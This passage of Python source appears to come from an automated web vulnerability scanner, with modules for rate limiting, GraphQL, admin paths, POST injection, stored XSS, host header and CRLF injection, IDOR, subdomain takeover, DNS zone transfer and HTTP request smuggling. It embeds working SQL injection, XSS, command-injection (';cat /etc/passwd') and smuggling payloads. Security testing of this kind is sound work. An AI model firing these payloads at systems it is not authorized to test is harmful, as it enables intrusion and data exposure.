                                "recommendation": "Use parameterized queries. Validate username length before database operations."})
                            found_bypass = True
                            break
                except Exception:
                    pass
            if found_bypass: break

    if not found_bypass:
        good("No authentication bypass detected")
    _module_done("authn_bypass")

# ═══ MODULE 23 — RATE LIMITING ═══════════════════════════════════
def rate_limit_check(url):
    if _module_skip("ratelimit"): info("Skipping rate limit (already done)"); return
    section("MODULE 23 — RATE LIMITING CHECK","⏱")
    LOGIN_PATH = None
    LOGIN_PATHS = ["/login","/admin/login","/wp-login.php","/signin","/api/login","/auth"]
    base = url.rstrip("/")
    # A real login endpoint must accept POST and expose a password-style form.
    for path in LOGIN_PATHS:
        try:
            r = rget(base + path, timeout=6)
            body_low = r.text.lower()
            looks_login = ("password" in body_low or "signin" in body_low or "log in" in body_low
                           or "login" in body_low) and ("<form" in body_low or r.status_code == 405)
            if r.status_code in (200, 405) and looks_login:
                LOGIN_PATH = base + path; break
        except Exception:
            pass
    # Also honour a login form the crawler discovered.
    if not LOGIN_PATH:
        try:
            for f in discover_injectable(url).get("forms", []):
                if f.get("method") == "POST" and any(
                        p.lower() in ("password","passwd","pass","pwd") for p in f.get("params", [])):
                    LOGIN_PATH = f["url"]; break
        except Exception:
            pass
    if not LOGIN_PATH:
        info("No login endpoint found — skipping login rate-limit test (not applicable)")
        _module_done("ratelimit"); return

    info(f"Sending 20 rapid login requests to {LOGIN_PATH}")
    blocked = False
    auth_like = False   # did the endpoint actually behave like a login?
    for i in range(20):
        try:
            r = rpost(LOGIN_PATH,
                      data={"username": f"user{i}", "password": "wrongpassword"},
                      timeout=5)
            if r.status_code in (200, 302, 400, 401, 403):
                auth_like = True
            if r.status_code in (429, 503):
                blocked = True
                good(f"Rate limiting detected at request {i+1} (HTTP {r.status_code})")
                add("ratelimit", {"severity": "Info",
                    "title": "Rate Limiting Detected",
                    "description": f"Server returned HTTP {r.status_code} after {i+1} rapid requests.",
                    "recommendation": "Rate limiting is working. Ensure it also covers authenticated endpoints and password reset flows."})
                break
            if "blocked" in r.text.lower() or "captcha" in r.text.lower():
                blocked = True
                good(f"CAPTCHA/block detected at request {i+1}")
                break
        except Exception:
            break
    if not blocked and auth_like:
        vuln("No rate limiting detected — brute-force attack possible", "High")
        add("ratelimit", {"severity": "High",
            "title": "No Rate Limiting on Login Endpoint",
            "description": f"20 rapid login requests to {LOGIN_PATH} were sent without triggering any rate limit or block. An attacker can run unlimited brute-force attempts.",
            "recommendation": "Implement rate limiting (max 5 attempts per 15 minutes per IP). Add CAPTCHA after 3 failures. Implement account lockout. Use Fail2Ban or similar."})
    elif not blocked:
        info("Login endpoint did not respond to POST like an auth form — skipping rate-limit verdict")
    _module_done("ratelimit")

# ═══ MODULE 24 — GRAPHQL (v9.0: introspection bypass + field suggestion + alias batching) ═
def graphql_scan(url):
    if _module_skip("graphql"): info("Skipping GraphQL (already done)"); return
    section("MODULE 24 — GRAPHQL SECURITY TESTING","📡")
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    GQL_ENDPOINTS = ["/graphql", "/api/graphql", "/graphql/v1", "/gql",
                     "/query", "/api/query", "/graphiql", "/playground"]

    gql_url = None
    for ep in GQL_ENDPOINTS:
        try:
            test = base + ep
            r = rpost(test, json={"query": "{__typename}"}, timeout=6)
            if r.status_code == 200 and ("data" in r.text or "typename" in r.text.lower()):
                gql_url = test
                good(f"GraphQL endpoint found: {gql_url}")
                break
        except Exception:
            pass

    if not gql_url:
        info("No GraphQL endpoint found")
        _module_done("graphql"); return

    # Test 1: Introspection enabled
    introspection_query = {"query": "{ __schema { queryType { name } } }"}
    try:
        r = rpost(gql_url, json=introspection_query, timeout=TIMEOUT)
        if "queryType" in r.text or "__schema" in r.text:
            vuln("GraphQL introspection is enabled — full schema exposed", "Medium")
            add("graphql", {"test": "introspection", "severity": "Medium",
                "title": "GraphQL Introspection Enabled",
                "description": "Full API schema is publicly accessible via introspection. Attackers can enumerate all types, queries, mutations, and fields.",
                "recommendation": "Disable introspection in production. Use query depth/complexity limits."})
    except Exception:
        pass

    # Test 2: Introspection bypass (v9.0)
    bypass_queries = [
        {"query": "{__schema{types{name}}}"},
        {"query": "query IntrospectionQuery { __schema { types { name } } }"},
        # Fragment bypass
        {"query": "fragment f on __Schema { queryType { name } } { ...f }"},
    ]
    for bq in bypass_queries:
        try:
            r = rpost(gql_url, json=bq, timeout=TIMEOUT)
            if ("types" in r.text or "__Schema" in r.text) and "errors" not in r.text.lower():
                vuln(f"GraphQL introspection bypass succeeded", "Medium")
                add("graphql", {"test": "introspection_bypass", "severity": "Medium",
                    "title": "GraphQL Introspection Bypass",
                    "description": "Introspection filtering was bypassed using an alternate query structure.",
                    "recommendation": "Block introspection at the resolver level, not just at the query name level."})
                break
        except Exception:
            pass

    # Test 3: Field suggestion attack (v9.0)
    suggestion_query = {"query": "{ _dummy_nonexistent_field }"}
    try:
        r = rpost(gql_url, json=suggestion_query, timeout=TIMEOUT)
        if "did you mean" in r.text.lower() or "suggestions" in r.text.lower():
            vuln("GraphQL field suggestion enabled — schema enumeration via typos", "Low")
            add("graphql", {"test": "field_suggestion", "severity": "Low",
                "title": "GraphQL Field Suggestion Enabled",
                "description": "Server suggests field names for typos. Attackers can enumerate fields by making intentional typos and reading suggestions.",
                "recommendation": "Disable field suggestions in production or return generic error messages."})
    except Exception:
        pass

    # Test 4: Alias batching / query flooding (v9.0)
    batch_query = {"query": " ".join([f"q{i}: __typename" for i in range(50)])}
    try:
        r = rpost(gql_url, json=batch_query, timeout=15)
        if r.status_code == 200 and "typename" in r.text.lower():
            vuln(f"GraphQL alias batching allowed — {50} aliases in one query", "Medium")
            add("graphql", {"test": "alias_batching", "severity": "Medium",
                "title": "GraphQL Alias Batching — Potential DoS / Brute-force Amplification",
                "description": "Server processed 50 aliases in a single query. Alias batching enables brute-force rate-limit bypass and query complexity amplification attacks.",
                "recommendation": "Implement query complexity limits and alias count restrictions. Use rate limiting per query, not per request."})
    except Exception:
        pass

    # Test 5: Mutation testing
    test_mutation = {"query": "mutation { createUser(input: {username:\"test\", password:\"test\"}) { id } }"}
    try:
        r = rpost(gql_url, json=test_mutation, timeout=TIMEOUT)
        if r.status_code == 200 and "errors" not in r.text.lower():
            warn(f"GraphQL mutation endpoint reachable — test manually for IDOR/auth bypass")
            add("graphql", {"test": "mutation_accessible", "severity": "Low",
                "title": "GraphQL Mutation Endpoint Accessible",
                "description": "Mutations are reachable without obvious authentication errors. Test manually for IDOR, privilege escalation, and mass assignment.",
                "recommendation": "Ensure all mutations require authentication. Apply authorization checks at the resolver level."})
    except Exception:
        pass

    _module_done("graphql")

# ═══ MODULE 25 — PRIVILEGE ESCALATION ════════════════════════════
def privesc_scan(url):
    if _module_skip("privesc"): info("Skipping privesc (already done)"); return
    section("MODULE 25 — PRIVILEGE ESCALATION PATHS","⚡")
    base = url.rstrip("/")
    ADMIN_PATHS = [
        "/admin","/admin/","/admin/users","/admin/config","/admin/settings",
        "/admin/dashboard","/admin/panel","/admin/db","/admin/sql",
        "/admin/logs","/admin/backup","/wp-admin","/wp-admin/users.php",
        "/administrator","/cpanel","/whm","/plesk","/webmin",
        "/phpmyadmin","/pma","/mysql","/adminer",
        "/jenkins","/sonar","/grafana","/kibana","/consul",
        "/api/v1/admin","/api/admin","/api/users","/api/config",
        "/debug","/trace","/env","/info","/status",
        "/_debug","/flask-debug","/django-admin",
        "/actuator","/actuator/env","/actuator/mappings",
        "/swagger-ui","/swagger-ui.html","/swagger-ui/index.html",
        "/api-docs","/redoc","/docs",
    ]
    # Catch-all baseline: if a random path returns 200, the server answers 200
    # for everything, so a 200 on an admin path proves nothing.
    _catchall_200 = False
    try:
        _rb = rget(base + "/zzdoesnotexist_" + hashlib.md5(base.encode()).hexdigest()[:8],
                   allow_redirects=False, timeout=6)
        _catchall_200 = (_rb.status_code == 200)
    except Exception:
        pass

    # Body markers that indicate an actual admin/sensitive interface (not just any 200).
    _ADMIN_SIGNS = ["login", "logout", "password", "dashboard", "sign in", "sign out",
                    "administrator", "control panel", "phpmyadmin", "grafana", "kibana",
                    "jenkins", "swagger", "actuator", "traceback", "debugger", "werkzeug debugger",
                    "console", "manage", "\"users\"", "secret", "token", "api key"]
    found_count = 0
    for path in ADMIN_PATHS:
        try:
            r = rget(base + path, allow_redirects=False, timeout=6)
            sc = r.status_code
            if sc == 200 and not _catchall_200:
                body_low = r.text[:4000].lower()
                has_sign = any(s in body_low for s in _ADMIN_SIGNS)
                # Only an unauthenticated 200 that *looks* like a sensitive
                # interface is reported; a plain 200 is left alone to avoid noise.
                if not has_sign:
                    continue
                vuln(f"[200] sensitive endpoint reachable without auth: {path}", "High")
                add("privesc", {"path": path, "status": sc, "severity": "High", "confirmed": True,
                    "title": f"Sensitive/Admin Endpoint Reachable Without Authentication: {path}",
                    "description": f"HTTP 200 at {base+path} and the response contains admin/sensitive "
                                   f"markers, so the interface appears accessible without authentication.",
                    "recommendation": "Require authentication and authorization for this endpoint. Restrict by IP/MFA. Remove diagnostic endpoints from production."})
                found_count += 1
            elif sc == 401 or sc == 403:
                # Access is DENIED here — the path exists but is protected. This is
                # informational (attack surface), not itself a vulnerability.
                add("privesc", {"path": path, "status": sc, "severity": "Info", "confirmed": True,
                    "title": f"Admin Path Present but Protected: {path} [{sc}]",
                    "description": f"HTTP {sc} at {base+path} — the endpoint exists but denies access. Protected, but confirms the surface exists.",
                    "recommendation": "Keep access controls in place; ensure the control cannot be bypassed (verb tampering, path tricks)."})
                found_count += 1
        except Exception:
            pass
    if found_count == 0:
        good("No admin/escalation paths found accessible")
    _module_done("privesc")

# ═══ MODULE 26 — POST INJECTION ══════════════════════════════════
def post_inject_scan(url):
    if _module_skip("post_inject"): info("Skipping POST injection (already done)"); return
    section("MODULE 26 — POST BODY INJECTION TESTING","📮")
    SQL_ERRORS = ["sql syntax","mysql_fetch","database error","pg_query","odbc sql",
                  "sqlite_","ora-","syntax error"]
    XSS_PAYLOADS_SHORT = ["<script>alert(1)</script>","<img src=x onerror=alert(1)>",
                          "'\"><script>alert(1)</script>"]
    SQLI_POST = ["'","' OR '1'='1","' OR 1=1--","1' ORDER BY 1--",
                 "' UNION SELECT NULL--","\" OR \"1\"=\"1"]
    CMDI_POST = [";id","|id","$(id)","`id`",";cat /etc/passwd"]
    POST_PARAMS = [
        {"username":"test","password":"test"},
        {"search":"test","q":"test"},
        {"name":"test","email":"test@test.com"},
        {"message":"hello","comment":"hello"},
        {"data":"test","input":"test"},
    ]
    found_issues = False
    for base_data in POST_PARAMS[:3]:
        for field in base_data:
            for payload in SQLI_POST + XSS_PAYLOADS_SHORT[:2] + CMDI_POST[:2]:
                data = dict(base_data)
                data[field] = payload
                try:
                    r = rpost(url, data=data, timeout=TIMEOUT)
                    body_low = r.text.lower()
                    if any(sig in body_low for sig in SQL_ERRORS):
                        vuln(f"POST SQL injection field='{field}' payload='{payload[:30]}'", "Critical")
                        add("post_inject", {"field": field, "payload": payload,
                            "type": "SQLi", "severity": "Critical",
                            "title": f"POST SQL Injection in Field '{field}'",
                            "description": f"Database error signature in POST response. Field '{field}' with payload '{payload[:80]}'.",
                            "recommendation": "Use parameterized queries for all POST body parameters."})
                        found_issues = True
                    elif ("<" in payload and ">" in payload and payload in r.text
                          and "html" in (r.headers.get("Content-Type", "").lower() + r.text[:200].lower())):
                        # Require real markup reflected un-encoded in an HTML response.
                        # (A bare "'" from a SQLi payload must not count just because
                        # the page happens to contain a quote character.)
                        vuln(f"POST XSS reflection field='{field}' payload='{payload[:30]}'", "High")
                        add("post_inject", {"field": field, "payload": payload,
                            "type": "XSS", "severity": "High", "confirmed": True,
                            "title": f"POST Reflected XSS in Field '{field}'",
                            "description": f"XSS payload reflected un-encoded in POST response. Field '{field}'.",
                            "recommendation": "HTML-encode all POST parameters before rendering. Implement CSP."})
                        found_issues = True
                    elif any(sig in body_low for sig in ["uid=","root:x:","www-data"]):
                        vuln(f"POST command injection field='{field}' payload='{payload[:30]}'", "Critical")
                        add("post_inject", {"field": field, "payload": payload,
                            "type": "CMDi", "severity": "Critical",
                            "title": f"POST Command Injection in Field '{field}'",
                            "description": f"Command output signature in POST response. Field '{field}'.",
                            "recommendation": "Never pass POST body data to shell functions. Apply strict input validation."})
                        found_issues = True
                except Exception:
                    pass
    if not found_issues:
        good("No POST injection detected")
    _module_done("post_inject")

# ═══ MODULE 27 — STORED XSS ══════════════════════════════════════
def stored_xss_scan(url):
    if _module_skip("stored_xss"): info("Skipping stored XSS (already done)"); return
    section("MODULE 27 — STORED XSS TESTING","💾")
    base = url.rstrip("/")
    # Unique token so a hit is unambiguous; markup must survive UN-encoded, which
    # is what separates a stored XSS from a store that correctly HTML-escapes.
    token = "wsst" + hashlib.md5(f"{url}{time.time()}".encode()).hexdigest()[:8]
    MARKUPS = [f"<svg onload=alert('{token}')>", f"<img src=x onerror=alert('{token}')>"]

    disc = {}
    try:
        disc = discover_injectable(url)
    except Exception:
        pass
    forms = list(disc.get("forms", []))
    FALLBACK_PATHS = ["/comment", "/comments", "/guestbook", "/feedback", "/contact",
                      "/message", "/review", "/post", "/posts", "/forum/post"]
    COMMON_FIELDS = ["comment", "message", "text", "content", "body", "name",
                     "title", "description", "review", "feedback", "author"]

    # Pages where stored content might surface on a later GET.
    view_pages = {url}
    view_pages.update(disc.get("pages", []))
    view_pages.update(f["url"] for f in forms)
    for p in FALLBACK_PATHS:
        view_pages.add(base + p)
    view_pages = list(view_pages)[:14]

    found = False

    def _recheck(where_submitted, field):
        """After submission, GET each view page and look for un-encoded markup."""
        for vp in view_pages:
            try:
                txt = rget(vp, timeout=TIMEOUT).text
            except Exception:
                continue
            hit = next((m for m in MARKUPS if m in txt), None)
            if hit:
                vuln(f"Stored XSS — payload submitted to {where_submitted} surfaces un-encoded at {vp}", "Critical")
                add("stored_xss", {"path": where_submitted, "surfaced_at": vp, "field": field,
                    "payload": hit, "confirmed": True, "severity": "Critical",
                    "title": "Stored (Persistent) XSS CONFIRMED",
                    "description": f"A payload submitted to '{where_submitted}' (field '{field}') is stored and later "
                                   f"served un-encoded at {vp}, so it executes for every visitor of that page.",
                    "recommendation": "HTML-encode stored content on output. Apply a strict Content-Security-Policy. Sanitize with a vetted library (e.g. DOMPurify).",
                    "evidence": f"Un-encoded markup {hit!r} present in a fresh GET of {vp}.",
                    "curl_cmd": f"curl -s '{vp}' | grep -F \"{token}\""})
                return True
        return False

    # 1) Discovered forms — submit markup into each field, then re-check view pages.
    for f in forms[:6]:
        if found:
            break
        method = f.get("method", "GET").upper()
        action = f["url"]
        fields = f.get("params", []) or COMMON_FIELDS
        for field in fields[:6]:
            for mk in MARKUPS:
                data = {fld: "test" for fld in fields}
                data[field] = mk
                try:
                    if method == "POST":
                        rpost(action, data=data, timeout=8)
                    else:
                        tu = urlparse(action)._replace(query=urlencode(data, doseq=True)).geturl()
                        rget(tu, timeout=8)
                except Exception:
                    continue
            if _recheck(action, field):
                found = True
                break

    # 2) Fallback: common submission paths with common field names (POST).
    if not found:
        for path in FALLBACK_PATHS:
            if found:
                break
            for mk in MARKUPS:
                data = {fld: mk for fld in COMMON_FIELDS}
                try:
                    rpost(base + path, data=data, timeout=8)
                except Exception:
                    continue
            if _recheck(base + path, "|".join(COMMON_FIELDS[:4]) + "..."):
                found = True

    if not found:
        good("No stored XSS detected (no persisted un-encoded markup observed)")
    _module_done("stored_xss")

# ═══ MODULE 28 — HOST HEADER INJECTION ═══════════════════════════
def host_header_injection(url):
    if _module_skip("hostheader"): info("Skipping host header injection (already done)"); return
    section("MODULE 28 — HOST HEADER INJECTION","🏠")
    EVIL_HOSTS = ["evil.com", "attacker.com", "localhost", "127.0.0.1",
                  "169.254.169.254", "internal.corp"]
    try:
        orig = rget(url, timeout=TIMEOUT)
        orig_body = orig.text
    except Exception as e:
        err(f"Host header injection baseline: {e}"); _module_done("hostheader"); return

    found_hhi = False
    for evil in EVIL_HOSTS:
        try:
            r = rget(url, headers={"Host": evil, "X-Forwarded-Host": evil}, timeout=TIMEOUT)
            if evil in r.text and evil not in orig_body:
                vuln(f"Host header reflected in response: Host={evil}", "High")
                add("hostheader", {"evil_host": evil, "severity": "High",
                    "title": f"Host Header Injection — '{evil}' Reflected",
                    "description": f"Injected Host: {evil} was reflected in the response body. This can lead to password reset poisoning, cache poisoning, and SSRF.",
                    "recommendation": "Whitelist allowed Host header values. Never use the Host header value in generated URLs without validation."})
                found_hhi = True
        except Exception:
            pass
    if not found_hhi:
        good("No host header injection detected")
    _module_done("hostheader")

# ═══ MODULE 29 — CRLF INJECTION ══════════════════════════════════
def crlf_scan(url):
    if _module_skip("crlf"): info("Skipping CRLF (already done)"); return
    section("MODULE 29 — CRLF INJECTION","↩")
    CRLF_PAYLOADS = [
        "%0d%0aSet-Cookie:crlftest=1",
        "%0aSet-Cookie:crlftest=1",
        "%0d%0aX-CRLF-Test:injected",
        "\r\nSet-Cookie:crlftest=1",
        "%E5%98%8A%E5%98%8DSet-Cookie:crlftest=1",
        "%0d%0a%0d%0a<script>alert(1)</script>",
    ]
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    all_params = list(params.keys()) if params else ["url","redirect","next","path"]
    found_crlf = False
    for param in all_params[:5]:
        for payload in CRLF_PAYLOADS:
            tp = {param: [payload]}
            test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
            try:
                r = rget(test_url, allow_redirects=False, timeout=6)
                if "crlftest" in str(r.headers).lower() or "x-crlf-test" in str(r.headers).lower():
                    vuln(f"CRLF injection param='{param}' payload='{payload[:40]}'", "High")
                    add("crlf", {"param": param, "payload": payload, "severity": "High",
                        "title": f"CRLF Injection in Parameter '{param}'",
                        "description": f"CRLF sequence injected a new HTTP header in the response. Parameter: '{param}'.",
                        "recommendation": "Strip or reject CR (\\r) and LF (\\n) characters from all user-supplied input used in HTTP headers."})
                    found_crlf = True
                    break
            except Exception:
                pass
        if found_crlf: break
    if not found_crlf:
        good("No CRLF injection detected")
    _module_done("crlf")

# ═══ MODULE 30 — IDOR ════════════════════════════════════════════
def idor_scan(url, skip_idor=False):
    if _module_skip("idor"): info("Skipping IDOR (already done)"); return
    if skip_idor: info("IDOR skipped (--no-idor flag)"); _module_done("idor"); return
    section("MODULE 30 — INSECURE DIRECT OBJECT REFERENCE (IDOR)","🔢")
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    # Find numeric params (likely object IDs)
    id_params = [p for p, v in params.items() if v and v[0].isdigit()]
    if not id_params:
        id_params = ["id","user_id","account","order","invoice","profile","doc",
                     "file","record","ticket","item","post","comment"]

    found_idor = False
    for param in id_params[:5]:
        try:
            orig_val = params.get(param, ["1"])[0]
            orig_id = int(orig_val) if orig_val.isdigit() else 1
            baseline_params = dict(params); baseline_params[param] = [str(orig_id)]
            baseline_url = parsed._replace(query=urlencode(baseline_params, doseq=True)).geturl()
            r_baseline = rget(baseline_url, timeout=TIMEOUT)
            baseline_len = len(r_baseline.text)
            for test_id in [orig_id - 1, orig_id + 1, orig_id + 100, 0, 1, 2, 999]:
                if test_id == orig_id or test_id < 0: continue
                tp = dict(params); tp[param] = [str(test_id)]
                test_url2 = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
                r_test = rget(test_url2, allow_redirects=False, timeout=TIMEOUT)
                if r_test.status_code == 200 and abs(len(r_test.text) - baseline_len) > 100:
                    vuln(f"Potential IDOR: param='{param}' original={orig_id} accessed={test_id}", "High")
                    add("idor", {"param": param, "original_id": orig_id,
                        "accessed_id": test_id, "severity": "High",
                        "title": f"Potential IDOR in Parameter '{param}'",
                        "description": f"Different response content when changing '{param}' from {orig_id} to {test_id}. This may indicate access to other users' data without authorization.",
                        "recommendation": "Implement server-side authorization checks for every object access. Use unpredictable object identifiers (UUIDs). Verify the authenticated user owns the requested object."})
                    found_idor = True
                    break
        except Exception:
            pass
        if found_idor: break
    if not found_idor:
        good("No obvious IDOR detected")
    _module_done("idor")

# ═══ MODULE 31 — SUBDOMAIN TAKEOVER ══════════════════════════════
def subdomain_takeover(url, subdomains=None):
    if _module_skip("subdomain_takeover"): info("Skipping subdomain takeover (already done)"); return
    section("MODULE 31 — SUBDOMAIN TAKEOVER CHECK","⚠")
    TAKEOVER_SIGS = {
        "GitHub Pages":    ["there isn't a github pages site here","for github pages"],
        "Heroku":          ["no such app","herokucdn.com","there's nothing here"],
        "AWS S3":          ["nosuchbucket","the specified bucket does not exist"],
        "Shopify":         ["sorry, this shop is currently unavailable"],
        "Zendesk":         ["help center closed","this zendesk is not configured"],
        "Netlify":         ["not found - request id"],
        "Surge.sh":        ["project not found"],
        "Bitbucket":       ["repository not found"],
        "Ghost":           ["the thing you were looking for is no longer here"],
        "Readme.io":       ["project doesnt exist... yet"],
        "Unbounce":        ["the requested url was not found"],
        "Squarespace":     ["no such page"],
        "Cargo":           ["404 not found"],
        "Fastly":          ["fastly error: unknown domain"],
        "Azure":           ["404 web site not found","microsoft azure"],
    }
    if not subdomains:
        subdomains = []
    parsed = urlparse(url)
    domain = parsed.netloc
    # Also check the main domain
    targets = [f"https://{s}" for s in subdomains[:20]] + [url]

    found_takeover = False
    for target in targets:
        try:
            r = rget(target, timeout=TIMEOUT)
            body_low = r.text.lower()[:5000]
            for svc, sigs in TAKEOVER_SIGS.items():
                if any(sig in body_low for sig in sigs):
                    vuln(f"Potential subdomain takeover [{svc}]: {target}", "High")
                    add("subdomain_takeover", {"target": target, "service": svc,
                        "severity": "High",
                        "title": f"Subdomain Takeover Risk — {svc} at {target}",
                        "description": f"The target {target} shows signs of an unclaimed {svc} resource. An attacker may be able to claim this and serve malicious content from your domain.",
                        "recommendation": "Delete the DNS record for unused subdomains. Claim the cloud resource or remove the CNAME pointing to it."})
                    found_takeover = True
                    break
        except Exception:
            pass
    if not found_takeover:
        good("No subdomain takeover indicators found")
    _module_done("subdomain_takeover")

# ═══ MODULE 32 — DNS ZONE TRANSFER ═══════════════════════════════
def dns_zone_transfer(domain):
    if _module_skip("dns_axfr"): info("Skipping DNS AXFR (already done)"); return
    section("MODULE 32 — DNS ZONE TRANSFER (AXFR)","📡")
    try:
        # Find authoritative nameservers
        result = subprocess.run(
            ["nslookup", "-type=NS", domain],
            capture_output=True, text=True, timeout=10
        )
        ns_servers = re.findall(r'nameserver\s*=\s*(\S+)', result.stdout, re.IGNORECASE)
        if not ns_servers:
            # Try dig
            try:
                r2 = subprocess.run(
                    ["dig", "NS", domain, "+short"],
                    capture_output=True, text=True, timeout=10
                )
                ns_servers = [s.strip().rstrip(".") for s in r2.stdout.splitlines() if s.strip()]
            except Exception:
                pass

        if not ns_servers:
            info(f"Could not determine nameservers for {domain}")
            _module_done("dns_axfr"); return

        info(f"Nameservers found: {', '.join(ns_servers[:5])}")
        for ns in ns_servers[:3]:
            ns = ns.rstrip(".")
            try:
                # Attempt AXFR
                axfr_result = subprocess.run(
                    ["dig", f"@{ns}", domain, "AXFR"],
                    capture_output=True, text=True, timeout=15
                )
                if "Transfer failed" in axfr_result.stdout or "REFUSED" in axfr_result.stdout:
                    good(f"Zone transfer refused by {ns}")
                elif axfr_result.stdout.count("\n") > 5 and domain in axfr_result.stdout:
                    vuln(f"DNS zone transfer ALLOWED from {ns}!", "High")
                    add("dns_axfr", {"nameserver": ns, "severity": "High",
                        "title": f"DNS Zone Transfer Allowed — {ns}",
                        "description": f"Nameserver {ns} allowed a full zone transfer (AXFR). This exposes your complete internal DNS infrastructure.",
                        "recommendation": "Configure nameservers to only allow zone transfers to authorized secondary nameservers. Restrict AXFR by IP."})
                else:
                    good(f"Zone transfer refused or empty from {ns}")
            except Exception as ex:
                vlog(f"AXFR attempt error {ns}: {ex}")
    except Exception as e:
        err(f"DNS AXFR: {e}")
    _module_done("dns_axfr")

# ═══ MODULE 33 — HTTP REQUEST SMUGGLING ══════════════════════════
def request_smuggling(url, skip_smuggling=False):
    if _module_skip("smuggling"): info("Skipping smuggling (already done)"); return
    if skip_smuggling: info("Smuggling skipped (--no-smuggling flag)"); _module_done("smuggling"); return
    section("MODULE 33 — HTTP REQUEST SMUGGLING","📨")

    # CL.TE payload
    CL_TE = (
        "POST / HTTP/1.1\r\n"
        f"Host: {urlparse(url).netloc}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 6\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "0\r\n"
        "\r\n"
        "G"
    )
    # TE.CL payload
    TE_CL = (
        "POST / HTTP/1.1\r\n"
        f"Host: {urlparse(url).netloc}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 4\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
        "5c\r\n"
        "GPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n"
        "0\r\n"
        "\r\n"
    )

    parsed = urlparse(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_tls = (parsed.scheme == "https")

    for label, payload in [("CL.TE", CL_TE), ("TE.CL", TE_CL)]:
        try:
            if use_tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(socket.socket(), server_hostname=host)
            else:
                s = socket.socket()
            s.settimeout(10)
            s.connect((host, port))
            s.send(payload.encode())
            s.settimeout(3)
            resp = b""
            try:
                while True:
                    chunk = s.recv(1024)
                    if not chunk: break
                    resp += chunk
            except socket.timeout:
                pass
            s.close()
            resp_str = resp.decode("utf-8", errors="replace")
            if "unrecognized method GPOST" in resp_str or "400" in resp_str[:50]:
                vuln(f"HTTP Request Smuggling ({label}) — server may be vulnerable", "High")
                add("smuggling", {"type": label, "severity": "High",
                    "title": f"HTTP Request Smuggling ({label}) Potential",
                    "description": f"Server response to {label} smuggling payload indicates potential vulnerability. Response: {resp_str[:200]}",
                    "recommendation": "Upgrade to HTTP/2. Normalize conflicting Content-Length/Transfer-Encoding headers. Use a modern reverse proxy that rejects ambiguous requests."})
            else:
                good(f"Smuggling {label}: no obvious indicator")
        except Exception as ex:
            vlog(f"Smuggling {label}: {ex}")
    _module_done("smuggling")


# ═══ COMPARISON MODE HELPER ═══════════════════════════════════════
def compare_reports(file1, file2):
    """Compare two JSON scan reports and show diff."""
    try:
        with open(file1) as f: r1 = json.load(f)
        with open(file2) as f: r2 = json.load(f)
        section("SCAN COMPARISON","🔄")
        cats = set(list(r1.keys()) + list(r2.keys()))
        for cat in sorted(cats):
            c1 = len(r1.get(cat,[]))
            c2 = len(r2.get(cat,[]))
            if c1 != c2:
                diff = c2 - c1
                arrow = "▲" if diff > 0 else "▼"
                col = Fore.RED if diff > 0 else Fore.GREEN
                print(f"  {col}{arrow} {cat}: {c1} → {c2} ({'+' if diff>0 else ''}{diff}){Style.RESET_ALL}")
            else:
                print(f"  {Fore.CYAN}= {cat}: {c1} (no change){Style.RESET_ALL}")
    except Exception as e:
        err(f"Comparison failed: {e}")

# ═══ REPORT BUILDER ═══════════════════════════════════════════════
def build_report(target, out_dir="./reports", cvss_min=0.0):
    os.makedirs(out_dir, exist_ok=True)
    ts   = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    base = os.path.join(out_dir, f"webscanpro_{ts}")

    # JSON — enhanced with confirmed/potential fields
    jpath = base + ".json"
    with open(jpath, "w", encoding="utf-8") as f:
        json.dump(dict(FINDINGS), f, indent=2, default=str)
    good(f"JSON report saved: {jpath}")

    # HTML report (Confirmed + Potential tiers)
    hpath = base + ".html"
    try:
        _build_html(target, hpath, cvss_min)
        good(f"HTML report saved: {hpath}")
    except Exception as _html_err:
        import traceback as _tb
        err(f"HTML report error: {_html_err}")
        err(_tb.format_exc()[-400:])
        with open(hpath, "w", encoding="utf-8") as _f:
            _f.write(f"<html><body><h1>WebScan Pro — Report Error</h1>"
                     f"<pre>{_html_err}</pre>"
                     f"<p>See JSON report: {jpath}</p></body></html>")
        warn(f"Fallback HTML saved: {hpath}")

    # Expert Validation Report (4th report — Critical/High manual verification)
    expert_path = base + "_expert.html"
    try:
        _build_expert_report(target, expert_path)
        good(f"Expert Validation Report saved: {expert_path}")
    except Exception as _exp_err:
        import traceback as _tb3
        err(f"Expert report error: {_exp_err}")
        err(_tb3.format_exc()[-400:])
        expert_path = None

    # Exploitation Guide (new — exact curl commands for each finding)
    try:
        exploit_guide_path = export_exploitation_guide(target, out_dir)
        good(f"Exploitation Guide saved: {exploit_guide_path}")
    except Exception as _eg_err:
        import traceback as _tb4
        err(f"Exploitation Guide error: {_eg_err}")
        err(_tb4.format_exc()[-400:])

    # Executive Summary Report (v13.0)
    exec_path = base + "_executive.html"
    try:
        _build_executive_report(target, exec_path)
    except Exception as _ex_err:
        warn(f"Executive report error: {_ex_err}")
        exec_path = None

    return hpath, jpath, expert_path

def _build_html(target, hpath, cvss_min=0.0):
    counts = _sev_counts()
    total  = _total()
    score  = _risk_score()
    elapsed_str = elapsed()
    ts_str = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    all_findings = []
    for cat, items in FINDINGS.items():
        meta = CAT_META.get(cat, {})
        icon, label = CAT_TITLES.get(cat, ("🔍", cat.upper()))
        for item in items:
            cvss_val = meta.get("cvss", 0.0)
            if cvss_val < cvss_min: continue
            all_findings.append({**item, "_cat": cat, "_icon": icon, "_label": label,
                                  "_owasp": meta.get("owasp",""),
                                  "_owasp_name": meta.get("owasp_name",""),
                                  "_cwe": meta.get("cwe",""),
                                  "_cvss": cvss_val,
                                  "_biz": meta.get("biz","")})

    sev_order = {"Critical":0,"High":1,"Medium":2,"Low":3,"Info":4}
    all_findings.sort(key=lambda x: sev_order.get(x.get("severity","Info"),5))

    # Chart.js data
